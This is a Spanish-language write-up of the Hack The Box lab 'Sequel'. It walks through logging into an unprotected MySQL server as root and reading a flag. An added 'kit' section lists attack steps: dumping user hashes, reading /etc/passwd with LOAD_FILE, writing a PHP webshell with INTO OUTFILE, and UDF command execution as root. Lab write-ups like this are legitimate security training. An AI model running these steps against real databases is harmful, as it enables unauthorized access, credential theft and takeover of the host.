# Sequel — HTB Starting Point (Tier 1)

**SO:** Linux · **Dificultad:** Very Easy · **Tema:** MySQL / MariaDB

## Resumen
Servidor de base de datos **MySQL/MariaDB** accesible con el usuario por defecto **sin contraseña**. Te conectas, exploras las bases de datos y encuentras la flag en una tabla.

## Pasos

**1. Escaneo**
```bash
nmap -sV -Pn <IP>
```
Puerto **3306** (MySQL/MariaDB) abierto.

**2. Conectar a la base de datos**
```bash
mysql -h <IP> -u root
```
(`-h` host, `-u root` usuario root; entra sin pedir contraseña.)

**3. Explorar las bases de datos**
```sql
show databases;
use htb;
show tables;
```

**4. Leer la tabla con la flag**
```sql
select * from config;
```
La flag aparece en una de las filas.

## Lección
Base de datos con el usuario **root sin contraseña** y accesible desde la red = acceso total a los datos. Credenciales por defecto / ausencia de autenticación.

**Idea de post-explotación:** una vez dentro de una BD, buscar credenciales en las tablas y **reutilizarlas en SSH**; o, si el usuario de SQL tiene privilegios altos (FILE / corre como root), escribir archivos o ejecutar comandos (UDF).

**OWASP:** A07:2021 – Identification and Authentication Failures

---

## Extra: enumeración y ataque de MySQL/MariaDB (kit completo del tema)

**Puerto:** 3306.

**Conexión:**
```bash
mysql -h <IP> -u root                 # sin contraseña
mysql -h <IP> -u usuario -p           # pide contraseña
```

**Enumeración dentro:**
```sql
select version();        -- versión
select user();           -- con qué usuario estoy
select system_user();
show databases;
use <basededatos>;
show tables;
describe <tabla>;
select * from <tabla>;   -- buscar credenciales, hashes, flags
```

**Comprobar privilegios para escalar:**
```sql
show variables like 'secure_file_priv';   -- ¿puedo escribir archivos y dónde?
select * from mysql.user;                 -- usuarios y hashes (si tengo acceso)
```

**Técnicas de post-explotación:**
- **Reutilizar credenciales** encontradas en las tablas → probarlas en SSH u otros servicios. (La más realista.)
- **Leer/escribir archivos** (si hay privilegio FILE):
  - `LOAD_FILE('/etc/passwd')` → leer archivos del sistema.
  - `INTO OUTFILE '/var/www/html/shell.php'` → escribir una webshell (solo **crea** archivos nuevos, no sobrescribe).
- **UDF exploitation** → si MySQL corre como root, cargar una librería para **ejecutar comandos** como root = compromiso total.

**Defensa:** no usar root sin contraseña, no exponer el 3306 a la red, limitar el privilegio FILE.
